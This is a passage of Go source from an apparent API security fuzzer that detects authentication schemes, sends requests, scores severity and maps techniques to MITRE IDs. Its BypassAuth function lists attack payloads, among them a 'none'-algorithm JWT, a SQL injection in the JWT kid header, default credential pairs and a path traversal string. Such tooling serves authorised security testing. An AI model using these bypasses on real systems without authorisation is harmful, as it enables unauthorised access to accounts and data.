		lower := strings.ToLower(cookie.Name)
		if strings.Contains(lower, "session") || strings.Contains(lower, "token") || strings.Contains(lower, "auth") || strings.Contains(lower, "jwt") {
			scheme.Type = AuthCookie
			scheme.Location = "cookie"
			scheme.Cookie = cookie.Name
			return scheme
		}
	}

	if resp.StatusCode == 401 || resp.StatusCode == 403 {
		scheme.Type = AuthAPIKey
		scheme.Location = "header"
		scheme.Header = "X-API-Key"
	}

	return scheme
}

func (f *APIFuzzer) BypassAuth(scheme AuthScheme) []AuthBypass {
	bypasses := []AuthBypass{
		{Technique: "remove_auth_header", Description: "Remove authentication header entirely", Confidence: 0.3},
		{Technique: "empty_token", Description: "Send empty authentication token", Payload: "Authorization: Bearer ", Confidence: 0.3},
		{Technique: "null_token", Description: "Send null as token value", Payload: "Authorization: Bearer null", Confidence: 0.2},
		{Technique: "method_override", Description: "Use X-HTTP-Method-Override to change to GET", Payload: "X-HTTP-Method-Override: GET", Confidence: 0.4},
		{Technique: "path_traversal", Description: "Access endpoint via path traversal", Payload: "../api/endpoint", Confidence: 0.3},
	}

	switch scheme.Type {
	case AuthBearer:
		bypasses = append(bypasses,
			AuthBypass{Technique: "jwt_none_alg", Description: "JWT with algorithm set to 'none'", Payload: "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.", Confidence: 0.6, MitreID: "T1550"},
			AuthBypass{Technique: "jwt_weak_secret", Description: "JWT signed with common weak secrets", Payload: "secret, password, 123456", Confidence: 0.5},
			AuthBypass{Technique: "jwt_kid_injection", Description: "JWT kid header SQL injection", Payload: `kid: "' UNION SELECT 'secret' --"`, Confidence: 0.4},
			AuthBypass{Technique: "jwt_jwk_injection", Description: "JWT with embedded JWK public key", Confidence: 0.4},
			AuthBypass{Technique: "jwt_expired_token", Description: "Use expired JWT token", Confidence: 0.3},
		)
	case AuthBasic:
		bypasses = append(bypasses,
			AuthBypass{Technique: "default_creds", Description: "Try default credentials", Payload: "admin:admin, admin:password, root:root", Confidence: 0.5},
			AuthBypass{Technique: "auth_header_case", Description: "Authorization header case variation", Payload: "AUTHORIZATION: Basic ...", Confidence: 0.2},
		)
	case AuthCookie:
		bypasses = append(bypasses,
			AuthBypass{Technique: "cookie_tampering", Description: "Modify session cookie values", Confidence: 0.4},
			AuthBypass{Technique: "cookie_bruteforce", Description: "Brute-force short session IDs", Confidence: 0.3},
			AuthBypass{Technique: "session_fixation", Description: "Set session ID before authentication", Confidence: 0.5, MitreID: "T1550"},
		)
	case AuthAPIKey:
		bypasses = append(bypasses,
			AuthBypass{Technique: "api_key_locations", Description: "Try API key in different locations (header, query, cookie)", Confidence: 0.4},
			AuthBypass{Technique: "api_key_common", Description: "Try common API key values", Payload: "test, demo, development, staging", Confidence: 0.3},
		)
	}

	return bypasses
}

func (f *APIFuzzer) sendRequest(method, targetURL string, headers map[string]string, body []byte) Response {
	var bodyReader *bytes.Reader
	if body != nil {
		bodyReader = bytes.NewReader(body)
	}

	var req *http.Request
	var err error
	if bodyReader != nil {
		req, err = http.NewRequest(method, targetURL, bodyReader)
	} else {
		req, err = http.NewRequest(method, targetURL, nil)
	}
	if err != nil {
		return Response{StatusCode: 0}
	}

	for k, v := range headers {
		req.Header.Set(k, v)
	}
	if f.config != nil {
		switch f.config.Auth.Type {
		case AuthBearer:
			req.Header.Set("Authorization", "Bearer "+f.config.Auth.Token)
		case AuthBasic:
			req.SetBasicAuth(f.config.Auth.User, f.config.Auth.Pass)
		case AuthCookie:
			req.Header.Set("Cookie", f.config.Auth.Cookie)
		case AuthAPIKey:
			h := f.config.Auth.Header
			if h == "" {
				h = "X-API-Key"
			}
			req.Header.Set(h, f.config.Auth.Token)
		}
	}

	start := time.Now()
	resp, err := f.client.Do(req)
	duration := time.Since(start)
	if err != nil {
		return Response{StatusCode: 0, Duration: duration}
	}
	defer resp.Body.Close()

	buf := make([]byte, 64*1024)
	n, _ := resp.Body.Read(buf)
	buf = buf[:n]

	return Response{
		StatusCode: resp.StatusCode,
		Headers:    headerMap(resp.Header),
		Body:       buf,
		Duration:   duration,
		Size:       n,
	}
}

func headerMap(h http.Header) map[string]string {
	m := make(map[string]string, len(h))
	for k, v := range h {
		m[k] = strings.Join(v, ", ")
	}
	return m
}

func (f *APIFuzzer) classifySeverity(technique FuzzTechnique, anomalies []Anomaly) Severity {
	maxConf := 0.0
	for _, a := range anomalies {
		if a.Confidence > maxConf {
			maxConf = a.Confidence
		}
	}

	switch technique {
	case TechniqueSQLi, TechniqueCommandInjection, TechniqueSSRF, TechniqueSSTI:
		if maxConf > 0.7 {
			return SeverityCritical
		}
		return SeverityHigh
	case TechniqueXSS, TechniquePathTraversal, TechniqueIDOR:
		if maxConf > 0.7 {
			return SeverityHigh
		}
		return SeverityMedium
	case TechniqueMassAssignment, TechniqueVerbTampering:
		return SeverityMedium
	default:
		return SeverityLow
	}
}

func (f *APIFuzzer) mitreForTechnique(technique FuzzTechnique) string {
	m := map[FuzzTechnique]string{
		TechniqueSQLi:             "T1190",
		TechniqueXSS:             "T1059.007",
		TechniqueSSRF:            "T1090",
		TechniqueSSTI:            "T1059",
		TechniquePathTraversal:   "T1083",
		TechniqueCommandInjection: "T1059",
		TechniqueIDOR:            "T1078",
		TechniqueMassAssignment:  "T1098",
	}
	if id, ok := m[technique]; ok {
		return id
	}
	return "T1190"
}

func (f *APIFuzzer) genID() string {
	b := make([]byte, 8)
	if _, err := rand.Read(b); err != nil {
		n, _ := rand.Int(rand.Reader, big.NewInt(99999999))
		return fmt.Sprintf("FUZZ-%08d", n.Int64())
	}
	return fmt.Sprintf("FUZZ-%x", b)
}
